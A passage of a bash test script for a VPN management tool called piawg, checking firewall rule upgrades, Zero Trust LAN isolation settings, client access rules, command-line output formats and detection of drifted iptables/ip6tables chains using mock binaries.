grep -q -- "-i %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu" "$LEGACY_UPG_DIR/awg0.conf" || fail "legacy_upg: -i %i TCPMSS not upgraded"
grep -q -- "-o %i -p tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu" "$LEGACY_UPG_DIR/awg0.conf" || fail "legacy_upg: -o %i TCPMSS not upgraded"
[[ "$(grep -c 'MASQUERADE' "$LEGACY_UPG_DIR/awg0.conf")" == "2" ]] || fail "legacy_upg: unexpected MASQUERADE line count"
[[ "$(grep -c -- '--clamp-mss-to-pmtu' "$LEGACY_UPG_DIR/awg0.conf")" == "2" ]] || fail "legacy_upg: unexpected TCPMSS line count"

# D. Backup & restore accepts new scoped -C || -I/-A and while -D hooks without -force
PIAWG_DIR="$SCOPE_DIR" PIAWG_BACKUP_DIR="$SCOPE_DIR/backups" "$PIAWG_BIN" -bk >/dev/null
scope_bk=$(ls -1 "$SCOPE_DIR/backups"/*.tgz | head -n1)
PIAWG_DIR="$SCOPE_DIR" PIAWG_BACKUP_DIR="$SCOPE_DIR/backups" "$PIAWG_BIN" -rs "$(basename "$scope_bk")" -y >/dev/null
pass "[Firewall] Enforce scoped FORWARD/NAT/TCPMSS rules, ordering, coexistence PostDown safety, idempotency, and legacy upgrade"

# 44. v2.0.0 Zero Trust LAN Isolation (init/upgrade/restore matrix, CLI, target normalization, mutual exclusion, atomic iptables/ip6tables, DOCKER-USER, -d drift, PTY & completions)

# 44a. Init & Upgrade Matrix
LAN_FRESH_DIR="$TMP_ROOT/lan_v2_fresh"
LAN_UPG_DIR="$TMP_ROOT/lan_v2_upg"
mkdir -p "$LAN_UPG_DIR/keys" "$LAN_UPG_DIR/configs"
echo "sPRIVATEKEY0000000000000000000000000000000=" > "$LAN_UPG_DIR/keys/server_priv"
echo "sPUBLICKEY00000000000000000000000000000000=" > "$LAN_UPG_DIR/keys/server_pub"
cat > "$LAN_UPG_DIR/awg0.conf" << 'EOF'
[Interface]
Address = 10.8.1.1/24
ListenPort = 443
MTU = 1280
PrivateKey = sPRIVATEKEY0000000000000000000000000000000=
EOF
chmod 600 "$LAN_UPG_DIR/awg0.conf"

PIAWG_ENTRYPOINT_INIT_ONLY=1 \
PIAWG_DIR="$LAN_FRESH_DIR" \
PIAWG_HOST="vpn.example.com" \
PIAWG_DNS1="192.168.1.11" \
PIAWG_IPV6_BLOCK="1" \
PATH="$V6_BIN:$PATH" \
PIAWG_PROC_IPV6_DIR="$V6_PROC" \
REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null

[[ -f "$LAN_FRESH_DIR/lan-access.conf" ]] || fail "v2.0: fresh install missing lan-access.conf"
[[ "$(cat "$LAN_FRESH_DIR/lan-access.conf")" == "default=deny" ]] || fail "v2.0: fresh install did not create default=deny"
[[ "$(stat -c '%a' "$LAN_FRESH_DIR/lan-access.conf")" == "600" ]] || fail "v2.0: lan-access.conf mode not 600"

upg_log=$(
  PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$LAN_UPG_DIR" \
  PIAWG_HOST="vpn.example.com" \
  PIAWG_IPV6_BLOCK="0" \
  REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
[[ "$(cat "$LAN_UPG_DIR/lan-access.conf")" == "default=allow" ]] || fail "v2.0: v1.x upgrade did not create default=allow"
echo "$upg_log" | grep -q "LAN isolation is paused (default=allow)" || fail "v2.0: v1.x upgrade missing transition startup notice: $upg_log"

cp "$LAN_UPG_DIR/awg0.conf" "$OBFS_LIVE_CONF"
upg_dbg=$(
  PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" \
  PIAWG_DIR="$LAN_UPG_DIR" REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -d 2>&1
)
echo "$upg_dbg" | grep -q "LAN isolation paused (default=allow)" || fail "v2.0: piawg -d missing default=allow transition warning: $upg_dbg"
pass "[LAN/Init] Separate fresh default=deny from v1.x upgrade default=allow with startup and -d notices"

# 44b. Stateful IPv4 + IPv6 simulator (with DOCKER-USER), client creation (-full, PTY, pure IPv4 rejection), target validation & mutual exclusion
LAN_BIN="$TMP_ROOT/lan_v2_bin"
LAN_STATE4="$TMP_ROOT/lan_v2_ipt4.json"
LAN_STATE6="$TMP_ROOT/lan_v2_ipt6.json"
LAN_RLOG="$TMP_ROOT/lan_v2_restore.log"
mkdir -p "$LAN_BIN"
cp "$SCOPE_BIN/awg" "$SCOPE_BIN/ip" "$SCOPE_BIN/ss" "$SCOPE_BIN/sysctl" "$SCOPE_BIN/pgrep" "$SCOPE_BIN/systemctl" "$LAN_BIN/"
cp "$SCOPE_BIN/iptables" "$LAN_BIN/iptables.impl"
cp "$SCOPE_BIN/iptables-restore" "$LAN_BIN/iptables-restore.impl"

cat > "$LAN_BIN/iptables" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$LAN_STATE4" exec "$LAN_BIN/iptables.impl" "\$@"
EOF
cat > "$LAN_BIN/iptables-restore" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$LAN_STATE4" SCOPE_RESTORE_LOG="$LAN_RLOG" exec "$LAN_BIN/iptables-restore.impl" "\$@"
EOF
cat > "$LAN_BIN/ip6tables" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$LAN_STATE6" exec "$LAN_BIN/iptables.impl" "\$@"
EOF
cat > "$LAN_BIN/ip6tables-restore" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$LAN_STATE6" SCOPE_RESTORE_LOG="$LAN_RLOG" exec "$LAN_BIN/iptables-restore.impl" "\$@"
EOF
chmod +x "$LAN_BIN/iptables" "$LAN_BIN/iptables-restore" "$LAN_BIN/ip6tables" "$LAN_BIN/ip6tables-restore"

# Pre-seed Host-mode DOCKER-USER + DOCKER-FORWARD + awg0 PostUp rules in IPv4 and IPv6
python3 - "$LAN_STATE4" "$LAN_STATE6" << 'PY'
import json, sys
s4, s6 = sys.argv[1:3]
with open(s4, "w") as f:
    json.dump({
        "filter": {
            "INPUT": [],
            "FORWARD": [
                "-j DOCKER-USER",
                "-j DOCKER-FORWARD",
                "-i awg0 -p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu",
                "-o awg0 -p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu",
                "-i awg0 -j ACCEPT",
                "-o awg0 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT",
            ],
            "DOCKER-USER": ["-j RETURN"],
        },
        "nat": {
            "POSTROUTING": ["-s 10.8.1.0/24 ! -o awg0 -j MASQUERADE"],
        },
    }, f)
with open(s6, "w") as f:
    json.dump({
        "filter": {
            "INPUT": [],
            "FORWARD": ["-i awg0 -j REJECT --reject-with icmp6-adm-prohibited"],
        }
    }, f)
PY

run_lan_v2() {
  PATH="$LAN_BIN:$PATH" \
  PIAWG_DIR="$LAN_FRESH_DIR" \
  PIAWG_NO_SUDO=1 \
  PIAWG_SKIP_SYNC=0 \
  PIAWG_TEST_LAN_FIREWALL=1 \
  REAL_AWG="$MOCK_AWG" \
    "$PIAWG_BIN" "$@"
}

# Pure IPv4 client name must be rejected
if ipv4_name_err=$(run_lan_v2 -a -n 192.168.1.50 -y 2>&1); then
  fail "v2.0: piawg -a accepted pure IPv4 client name: $ipv4_name_err"
fi
echo "$ipv4_name_err" | grep -q "cannot be an IPv4 address" || fail "v2.0: unexpected error for IPv4 client name: $ipv4_name_err"

# Add clients: my-phone (-full), friend1 (WAN-only via -y), friend2 (PTY interactive Enter -> WAN-only, then -allow)
run_lan_v2 -a -n my-phone -full -y >/dev/null
run_lan_v2 -a -n friend1 -y >/dev/null
PATH="$LAN_BIN:$PATH" PIAWG_DIR="$LAN_FRESH_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 REAL_AWG="$MOCK_AWG" \
  run_pty 10 "|n" "$PIAWG_BIN" -a friend2 >/dev/null
# Also test PTY interactive 'y' for full LAN access
pty_full_out=$(
  PATH="$LAN_BIN:$PATH" PIAWG_DIR="$LAN_FRESH_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" \
  run_pty 10 "y|n" "$PIAWG_BIN" -a admin-pad
)
echo "$pty_full_out" | grep -q "LAN: full" || fail "v2.0: PTY 'y' on Allow full LAN access did not grant full: $pty_full_out"
run_lan_v2 -r admin-pad -y >/dev/null
! grep -q "admin-pad" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: piawg -r left admin-pad in lan-access.conf"

# Mutual exclusion on full client (my-phone): both -allow and -deny must fail with exact message
for sub_op in -allow -deny; do
  if mutex_err=$(run_lan_v2 -lan "$sub_op" my-phone 192.168.1.50 2>&1); then
    fail "v2.0: piawg -lan $sub_op succeeded on -full client"
  fi
  echo "$mutex_err" | grep -Fq 'my-phone currently has full LAN access. Run "piawg -lan -reset my-phone" first to allow only specific IPs or ports.' || \
    fail "v2.0: wrong mutual exclusion message for $sub_op: $mutex_err"
done

# Target validation rejections (public WAN IP, /0, port ranges, invalid proto, double-dash, atomic multi-target rollback)
for bad_t in "8.8.8.8" "1.1.1.1:443/tcp" "0.0.0.0/0" "192.168.1.50:0" "192.168.1.50:70000" "192.168.1.50:8000-8010/tcp" "192.168.1.50:80/icmp" "192.168.1.50/tcp"; do
  if run_lan_v2 -lan -allow friend2 "$bad_t" &>/dev/null; then
    fail "v2.0: -lan -allow accepted invalid/public target '$bad_t'"
  fi
done
wan_rej_err=$(run_lan_v2 -lan -allow friend2 8.8.8.8 2>&1 || true)
echo "$wan_rej_err" | grep -q "public WAN traffic is already allowed by default" || fail "v2.0: public WAN IP rejection missing clear note: $wan_rej_err"

# Atomic multi-target check: valid target + invalid target must NOT save valid target
if run_lan_v2 -lan -allow friend2 192.168.1.50 8.8.8.8 &>/dev/null; then
  fail "v2.0: mixed valid+invalid -allow should fail"
fi
! grep -q "friend2" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: failed multi-target -allow partially mutated lan-access.conf"

for bad_flag in --full --allow --deny --reset --default --help; do
  if run_lan_v2 -lan "$bad_flag" &>/dev/null; then
    fail "v2.0: -lan accepted double-dash flag '$bad_flag'"
  fi
done

# Canonical normalization, protocol merge (/tcp + /udp -> omit proto), and protocol split (-deny /udp -> /tcp)
run_lan_v2 -lan -allow friend2 192.168.1.50/32:8096/TCP 192.168.2.99/24 100.64.9.5 >/dev/null
grep -qx "friend2 192.168.1.50:8096/tcp" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: /32:8096/TCP not canonicalized"
grep -qx "friend2 192.168.2.0/24" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: 192.168.2.99/24 host bits not masked"
grep -qx "friend2 100.64.9.5/32" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: bare CGNAT IP not normalized to /32"

run_lan_v2 -lan -allow friend2 192.168.1.50:8096/udp >/dev/null
grep -qx "friend2 192.168.1.50:8096" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: /tcp + /udp did not collapse to TCP+UDP"
run_lan_v2 -lan -deny friend2 192.168.1.50:8096/udp 100.64.9.5 >/dev/null
grep -qx "friend2 192.168.1.50:8096/tcp" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: denying /udp from TCP+UDP did not leave /tcp"
! grep -q "100.64.9.5" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: 100.64.9.5/32 not removed via bare IP -deny"

# Running -full on a client with specific rules clears them and emits exact spec message
run_lan_v2 -lan -allow friend1 192.168.1.99:22/tcp >/dev/null
full_clr_out=$(run_lan_v2 -lan -full friend1)
echo "$full_clr_out" | grep -Fxq "friend1 now has full LAN access (previous specific rules cleared)." || \
  fail "v2.0: -full over specific rules emitted wrong message: $full_clr_out"
run_lan_v2 -lan -reset friend1 >/dev/null
! grep -q "^friend1 " "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: -reset did not clear friend1 rules"
pass "[LAN/CLI] Handle -full creation, IPv4 name guard, target normalization, protocol merge/split, and mutual exclusion"

# 44c. Terminal Output Formats (piawg -lan overview, piawg -lan <client> 5-field detail, piawg -l 4th column, disabled & default=allow states)
ov_deny=$(run_lan_v2 -lan | cat)
echo "$ov_deny" | grep -Fxq "Default Policy: Deny (WAN-only)" || fail "v2.0: overview header mismatch:\n$ov_deny"
! echo "$ov_deny" | grep -q "^DNS (internal):" || fail "v2.0: overview should not show global DNS (internal) header:\n$ov_deny"
echo "$ov_deny" | awk '$1=="Client" && $2=="IP" && $3=="Internal" && $4=="DNS" && $5=="LAN" && $6=="Access"{f=1} END{exit !f}' || fail "v2.0: overview table header mismatch:\n$ov_deny"
echo "$ov_deny" | awk '$1=="my-phone" && $2=="10.8.1.2" && $3=="192.168.1.11" && $4=="Full"{f=1} END{exit !f}' || fail "v2.0: my-phone row mismatch:\n$ov_deny"
echo "$ov_deny" | awk '$1=="friend1" && $2=="10.8.1.3" && $3=="192.168.1.11" && $4=="None"{f=1} END{exit !f}' || fail "v2.0: friend1 row mismatch:\n$ov_deny"
echo "$ov_deny" | awk '$1=="friend2" && $2=="10.8.1.4" && $3=="192.168.1.11" && $4=="Limited" && $5=="(192.168.1.50:8096/tcp," && $6=="192.168.2.0/24)"{f=1} END{exit !f}' || fail "v2.0: friend2 row mismatch:\n$ov_deny"

det_full=$(run_lan_v2 -lan my-phone)
printf '%s\n' "$det_full" | diff -u - <(cat << 'EOF'
Client:         my-phone
IP:             10.8.1.2
LAN Access:     Full
Allowed:        *
Internal DNS:   192.168.1.11:53/tcp,udp
EOF
) || fail "v2.0: detail output mismatch for full client"

det_wan=$(run_lan_v2 -lan friend1)
printf '%s\n' "$det_wan" | diff -u - <(cat << 'EOF'
Client:         friend1
IP:             10.8.1.3
LAN Access:     None
Allowed:        -
Internal DNS:   192.168.1.11:53/tcp,udp
EOF
) || fail "v2.0: detail output mismatch for WAN-only client"

det_lim=$(run_lan_v2 -lan friend2)
printf '%s\n' "$det_lim" | diff -u - <(cat << 'EOF'
Client:         friend2
IP:             10.8.1.4
LAN Access:     Limited
Allowed:        192.168.1.50:8096/tcp, 192.168.2.0/24
Internal DNS:   192.168.1.11:53/tcp,udp
EOF
) || fail "v2.0: detail output mismatch for limited client"

l_deny=$(run_lan_v2 -l)
! echo "$l_deny" | grep -qE "LAN Access|LAN:|WAN-only" || \
  fail "v2.0: piawg -l should not display LAN status column:\n$l_deny"

# Switch to default=allow -> verify preserved rules, Open (isolation paused) detail, overview (saved), and piawg -l omits LAN status
run_lan_v2 -lan -default allow >/dev/null
grep -qx "default=allow" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: -default allow did not update line 1"
grep -qx "my-phone full" "$LAN_FRESH_DIR/lan-access.conf" && grep -qx "friend2 192.168.1.50:8096/tcp" "$LAN_FRESH_DIR/lan-access.conf" || \
  fail "v2.0: -default allow lost saved client rules"

ov_allow=$(run_lan_v2 -lan | cat)
echo "$ov_allow" | grep -Fxq "Default Policy: Allow (isolation paused)" || fail "v2.0: allow overview header mismatch:\n$ov_allow"
echo "$ov_allow" | awk '$1=="my-phone" && $2=="10.8.1.2" && $3=="192.168.1.11" && $4=="Open" && $5=="(saved:" && $6=="Full)"{f=1} END{exit !f}' || fail "v2.0: allow overview my-phone mismatch:\n$ov_allow"
echo "$ov_allow" | awk '$1=="friend1" && $2=="10.8.1.3" && $3=="192.168.1.11" && $4=="Open" && NF==4{f=1} END{exit !f}' || fail "v2.0: allow overview friend1 mismatch:\n$ov_allow"
echo "$ov_allow" | awk '$1=="friend2" && $2=="10.8.1.4" && $3=="192.168.1.11" && $4=="Open" && $5=="(saved:" && $6=="192.168.1.50:8096/tcp," && $7=="192.168.2.0/24)"{f=1} END{exit !f}' || fail "v2.0: allow overview friend2 mismatch:\n$ov_allow"

det_open=$(run_lan_v2 -lan friend2)
printf '%s\n' "$det_open" | diff -u - <(cat << 'EOF'
Client:         friend2
IP:             10.8.1.4
LAN Access:     Open (isolation paused)
Allowed:        192.168.1.50:8096/tcp, 192.168.2.0/24 (saved)
Internal DNS:   192.168.1.11:53/tcp,udp
EOF
) || fail "v2.0: detail output mismatch under default=allow"

l_allow=$(run_lan_v2 -l)
! echo "$l_allow" | grep -qE "LAN Access|LAN:|WAN-only" || fail "v2.0: piawg -l should not show LAN status under default=allow:\n$l_allow"

# Switch back to default=deny (no lockout prompt because my-phone is enabled & full)
run_lan_v2 -lan -default deny </dev/null >/dev/null
pass "[LAN/CLI] Format fixed-column outputs for -lan overview, 5-field detail, -l compact status, and default=allow state"

# 44d. Atomic firewall verification (iptables-restore --noflush, ip6tables, DOCKER-USER, -off/-on, -sync DNS, lockout warning & piawg -d drift)
! grep -q "noflush=0" "$LAN_RLOG" || fail "v2.0: iptables-restore ran WITHOUT --noflush!"
grep -q "noflush=1" "$LAN_RLOG" || fail "v2.0: iptables-restore --noflush was never recorded"

python3 - "$LAN_STATE4" "$LAN_STATE6" << 'PY' || fail "v2.0: live IPv4/IPv6 firewall ruleset verification failed"
import json, sys
s4 = json.load(open(sys.argv[1]))
s6 = json.load(open(sys.argv[2]))

f4 = s4["filter"]
assert f4["INPUT"][0] == "-i awg0 -j PIAWG_LAN_IN_awg0", f"INPUT hook missing: {f4['INPUT']}"
assert "-i awg0 -j PIAWG_LAN_awg0" not in f4["INPUT"], f"Legacy PIAWG_LAN_awg0 hook lingered in INPUT: {f4['INPUT']}"
assert f4["FORWARD"][0] == "-i awg0 -j PIAWG_LAN_awg0", f"FORWARD hook not at top: {f4['FORWARD']}"
assert f4["DOCKER-USER"][0] == "-i awg0 -j PIAWG_LAN_awg0", f"DOCKER-USER hook not at top: {f4['DOCKER-USER']}"
# Ensure TCPMSS rules in FORWARD were preserved (because --noflush was used and chain uses -j RETURN)
assert any("--clamp-mss-to-pmtu" in r for r in f4["FORWARD"]), f"TCPMSS lost from FORWARD: {f4['FORWARD']}"

exp_chain4 = [
    "-m conntrack --ctstate RELATED,ESTABLISHED -j RETURN",
    "-s 10.8.1.2/32 -d 192.168.1.11/32 -p udp -m udp --dport 53 -j RETURN",
    "-s 10.8.1.2/32 -p udp -m conntrack --ctstate DNAT --ctorigdst 192.168.1.11/32 --ctorigdstport 53 -j RETURN",
    "-s 10.8.1.2/32 -d 192.168.1.11/32 -p tcp -m tcp --dport 53 -j RETURN",
    "-s 10.8.1.2/32 -p tcp -m conntrack --ctstate DNAT --ctorigdst 192.168.1.11/32 --ctorigdstport 53 -j RETURN",
    "-s 10.8.1.3/32 -d 192.168.1.11/32 -p udp -m udp --dport 53 -j RETURN",
    "-s 10.8.1.3/32 -p udp -m conntrack --ctstate DNAT --ctorigdst 192.168.1.11/32 --ctorigdstport 53 -j RETURN",
    "-s 10.8.1.3/32 -d 192.168.1.11/32 -p tcp -m tcp --dport 53 -j RETURN",
    "-s 10.8.1.3/32 -p tcp -m conntrack --ctstate DNAT --ctorigdst 192.168.1.11/32 --ctorigdstport 53 -j RETURN",
    "-s 10.8.1.4/32 -d 192.168.1.11/32 -p udp -m udp --dport 53 -j RETURN",
    "-s 10.8.1.4/32 -p udp -m conntrack --ctstate DNAT --ctorigdst 192.168.1.11/32 --ctorigdstport 53 -j RETURN",
    "-s 10.8.1.4/32 -d 192.168.1.11/32 -p tcp -m tcp --dport 53 -j RETURN",
    "-s 10.8.1.4/32 -p tcp -m conntrack --ctstate DNAT --ctorigdst 192.168.1.11/32 --ctorigdstport 53 -j RETURN",
    "-s 10.8.1.2/32 -j RETURN",
    "-s 10.8.1.4/32 -d 192.168.1.50/32 -p tcp -m tcp --dport 8096 -j RETURN",
    "-s 10.8.1.4/32 -p tcp -m conntrack --ctstate DNAT --ctorigdst 192.168.1.50/32 --ctorigdstport 8096 -j RETURN",
    "-s 10.8.1.4/32 -d 192.168.2.0/24 -j RETURN",
    "-s 10.8.1.4/32 -m conntrack --ctstate DNAT --ctorigdst 192.168.2.0/24 -j RETURN",
    "-p tcp -d 192.168.0.0/16 -j REJECT --reject-with tcp-reset",
    "-d 192.168.0.0/16 -j REJECT --reject-with icmp-admin-prohibited",
    "-p tcp -d 10.0.0.0/8 -j REJECT --reject-with tcp-reset",
    "-d 10.0.0.0/8 -j REJECT --reject-with icmp-admin-prohibited",
    "-p tcp -d 172.16.0.0/12 -j REJECT --reject-with tcp-reset",
    "-d 172.16.0.0/12 -j REJECT --reject-with icmp-admin-prohibited",
    "-p tcp -d 169.254.0.0/16 -j REJECT --reject-with tcp-reset",
    "-d 169.254.0.0/16 -j REJECT --reject-with icmp-admin-prohibited",
    "-p tcp -d 100.64.0.0/10 -j REJECT --reject-with tcp-reset",
    "-d 100.64.0.0/10 -j REJECT --reject-with icmp-admin-prohibited",
    "-p tcp -d 224.0.0.0/4 -j REJECT --reject-with tcp-reset",
    "-d 224.0.0.0/4 -j REJECT --reject-with icmp-admin-prohibited",
    "-p tcp -d 240.0.0.0/4 -j REJECT --reject-with tcp-reset",
    "-d 240.0.0.0/4 -j REJECT --reject-with icmp-admin-prohibited",
]
assert f4["PIAWG_LAN_awg0"] == exp_chain4, f"IPv4 chain mismatch!\nGot: {f4['PIAWG_LAN_awg0']}\nExp: {exp_chain4}"

exp_in_chain4 = [
    "-m conntrack --ctstate RELATED,ESTABLISHED -j RETURN",
    "-s 10.8.1.2/32 -d 192.168.1.11/32 -p udp -m udp --dport 53 -j RETURN",
    "-s 10.8.1.2/32 -d 192.168.1.11/32 -p tcp -m tcp --dport 53 -j RETURN",
    "-s 10.8.1.3/32 -d 192.168.1.11/32 -p udp -m udp --dport 53 -j RETURN",
    "-s 10.8.1.3/32 -d 192.168.1.11/32 -p tcp -m tcp --dport 53 -j RETURN",
    "-s 10.8.1.4/32 -d 192.168.1.11/32 -p udp -m udp --dport 53 -j RETURN",
    "-s 10.8.1.4/32 -d 192.168.1.11/32 -p tcp -m tcp --dport 53 -j RETURN",
    "-s 10.8.1.2/32 -j RETURN",
    "-s 10.8.1.4/32 -d 192.168.1.50/32 -p tcp -m tcp --dport 8096 -j RETURN",
    "-s 10.8.1.4/32 -d 192.168.2.0/24 -j RETURN",
    "-p tcp -j REJECT --reject-with tcp-reset",
    "-j REJECT",
]
assert f4["PIAWG_LAN_IN_awg0"] == exp_in_chain4, f"IPv4 INPUT chain mismatch!\nGot: {f4['PIAWG_LAN_IN_awg0']}\nExp: {exp_in_chain4}"

f6 = s6["filter"]
assert f6["INPUT"][0] == "-i awg0 -j PIAWG_LAN_IN_awg0", f"IPv6 INPUT hook missing: {f6['INPUT']}"
assert "-i awg0 -j PIAWG_LAN_awg0" not in f6["INPUT"], f"Legacy IPv6 PIAWG_LAN_awg0 hook lingered in INPUT: {f6['INPUT']}"
assert f6["FORWARD"][0] == "-i awg0 -j PIAWG_LAN_awg0", f"IPv6 FORWARD hook missing: {f6['FORWARD']}"
exp_chain6 = [
    "-m conntrack --ctstate RELATED,ESTABLISHED -j RETURN",
    "-s fd00:10:8:1::2/128 -j RETURN",
    "-p tcp -d fc00::/7 -j REJECT --reject-with tcp-reset",
    "-d fc00::/7 -j REJECT --reject-with icmp6-adm-prohibited",
    "-p tcp -d fe80::/10 -j REJECT --reject-with tcp-reset",
    "-d fe80::/10 -j REJECT --reject-with icmp6-adm-prohibited",
    "-p tcp -d ff00::/8 -j REJECT --reject-with tcp-reset",
    "-d ff00::/8 -j REJECT --reject-with icmp6-adm-prohibited",
]
assert f6["PIAWG_LAN_awg0"] == exp_chain6, f"IPv6 chain mismatch!\nGot: {f6['PIAWG_LAN_awg0']}\nExp: {exp_chain6}"
exp_in_chain6 = [
    "-m conntrack --ctstate RELATED,ESTABLISHED -j RETURN",
    "-s fd00:10:8:1::2/128 -j RETURN",
    "-p tcp -j REJECT --reject-with tcp-reset",
    "-j REJECT",
]
assert f6["PIAWG_LAN_IN_awg0"] == exp_in_chain6, f"IPv6 INPUT chain mismatch!\nGot: {f6['PIAWG_LAN_IN_awg0']}\nExp: {exp_in_chain6}"
PY

# Verify piawg -d passes against live IPv4 + IPv6 PIAWG_LAN_awg0 & PIAWG_LAN_IN_awg0
cp "$LAN_FRESH_DIR/awg0.conf" "$OBFS_LIVE_CONF"
lan_dbg_ok=$(
  PATH="$LAN_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" \
  PIAWG_DIR="$LAN_FRESH_DIR" REAL_AWG="$LAN_BIN/awg" "$PIAWG_BIN" -d 2>&1
) || fail "v2.0: piawg -d failed on valid live LAN firewall: $lan_dbg_ok"
echo "$lan_dbg_ok" | grep -q "Zero Trust LAN isolation active (PIAWG_LAN_awg0 & PIAWG_LAN_IN_awg0 in sync with lan-access.conf)" || \
  fail "v2.0: piawg -d missing LAN isolation OK line: $lan_dbg_ok"

# Missing tcp-reset rule -> piawg -d MUST detect drift and exit non-zero!
python3 - "$LAN_STATE4" << 'PY'
import json, sys
p = sys.argv[1]
st = json.load(open(p))
st["filter"]["PIAWG_LAN_awg0"] = [r for r in st["filter"]["PIAWG_LAN_awg0"] if "--reject-with tcp-reset" not in r]
json.dump(st, open(p, "w"))
PY
if rst_drift_dbg=$(PATH="$LAN_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_DIR="$LAN_FRESH_DIR" REAL_AWG="$LAN_BIN/awg" "$PIAWG_BIN" -d 2>&1); then
  fail "v2.0: piawg -d did not fail when tcp-reset rules were missing from PIAWG_LAN_awg0!"
fi
echo "$rst_drift_dbg" | grep -q "LAN isolation check failed: iptables PIAWG_LAN_awg0 rules out of sync" || \
  fail "v2.0: piawg -d missing drift failure reason for missing tcp-reset: $rst_drift_dbg"

# Silent firewall flush -> piawg -d MUST detect drift and exit non-zero!
"$LAN_BIN/iptables" -t filter -F PIAWG_LAN_awg0
if flush_dbg=$(PATH="$LAN_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_DIR="$LAN_FRESH_DIR" REAL_AWG="$LAN_BIN/awg" "$PIAWG_BIN" -d 2>&1); then
  fail "v2.0: piawg -d did not fail after silent PIAWG_LAN_awg0 flush!"
fi
echo "$flush_dbg" | grep -q "LAN isolation check failed: iptables PIAWG_LAN_awg0 rules out of sync" || \
  fail "v2.0: piawg -d missing drift failure reason: $flush_dbg"

# Per-client DNS edit + piawg -sync preserves per-client DNS = and atomically reloads & heals firewall
sed -i 's|^DNS = .*|DNS = 1.1.1.1|' "$LAN_FRESH_DIR/configs/friend1.conf"
sed -i 's|^DNS = .*|DNS = 192.168.1.22, 8.8.8.8|' "$LAN_FRESH_DIR/configs/friend2.conf"
run_lan_v2 -sync -dry-run >/dev/null
# -dry-run must NOT have reloaded firewall yet
if PATH="$LAN_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_DIR="$LAN_FRESH_DIR" REAL_AWG="$LAN_BIN/awg" "$PIAWG_BIN" -d &>/dev/null; then
  fail "v2.0: -sync -dry-run unexpectedly mutated live firewall"
fi
run_lan_v2 -sync >/dev/null
grep -qx "DNS = 1.1.1.1" "$LAN_FRESH_DIR/configs/friend1.conf" || fail "v2.0: -sync overwrote friend1 custom DNS"
grep -qx "DNS = 192.168.1.22, 8.8.8.8" "$LAN_FRESH_DIR/configs/friend2.conf" || fail "v2.0: -sync overwrote friend2 custom DNS"
run_lan_v2 -lan friend1 | grep -Fxq "Internal DNS:   -" || fail "v2.0: friend1 with public DNS 1.1.1.1 did not show Internal DNS:   -"
run_lan_v2 -lan friend2 | grep -Fxq "Internal DNS:   192.168.1.22:53/tcp,udp" || fail "v2.0: friend2 updated internal DNS not reflected"
PATH="$LAN_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_DIR="$LAN_FRESH_DIR" REAL_AWG="$LAN_BIN/awg" "$PIAWG_BIN" -d >/dev/null || \
  fail "v2.0: piawg -sync did not heal & reload PIAWG_LAN_awg0"

# Disable my-phone (-off): preserved in lan-access.conf, shown as disabled (saved) in -lan, omitted from live firewall, and triggers lockout warning on -default deny!
run_lan_v2 -off my-phone -y >/dev/null
grep -qx "my-phone full" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: -off deleted my-phone from lan-access.conf"
! grep -q "10.8.1.2/32" "$LAN_STATE4" || fail "v2.0: disabled client my-phone remained in live IPv4 PIAWG_LAN_awg0"
! grep -q "fd00:10:8:1::2/128" "$LAN_STATE6" || fail "v2.0: disabled client my-phone remained in live IPv6 PIAWG_LAN_awg0"
ov_dis=$(run_lan_v2 -lan | cat)
echo "$ov_dis" | awk '$1=="my-phone" && $2=="10.8.1.2" && $3=="192.168.1.11" && $4=="Disabled" && $5=="(saved:" && $6=="Full)"{f=1} END{exit !f}' || \
  fail "v2.0: disabled client row mismatch in -lan overview:\n$ov_dis"
echo "$ov_dis" | awk '$1=="friend1" && $2=="10.8.1.3" && $3=="-" && $4=="None"{f=1} END{exit !f}' || \
  fail "v2.0: friend1 public DNS row mismatch in -lan overview:\n$ov_dis"
echo "$ov_dis" | awk '$1=="friend2" && $2=="10.8.1.4" && $3=="192.168.1.22" && $4=="Limited"{f=1} END{exit !f}' || \
  fail "v2.0: friend2 custom internal DNS row mismatch in -lan overview:\n$ov_dis"

# Switch to allow, then verify lockout warning triggers on -default deny because only a DISABLED client has -full!
run_lan_v2 -lan -default allow >/dev/null
if run_lan_v2 -lan -default deny </dev/null &>/dev/null; then
  fail "v2.0: non-TTY -default deny without -y should abort when only a disabled client has -full"
fi
pty_lock_cancel=$(
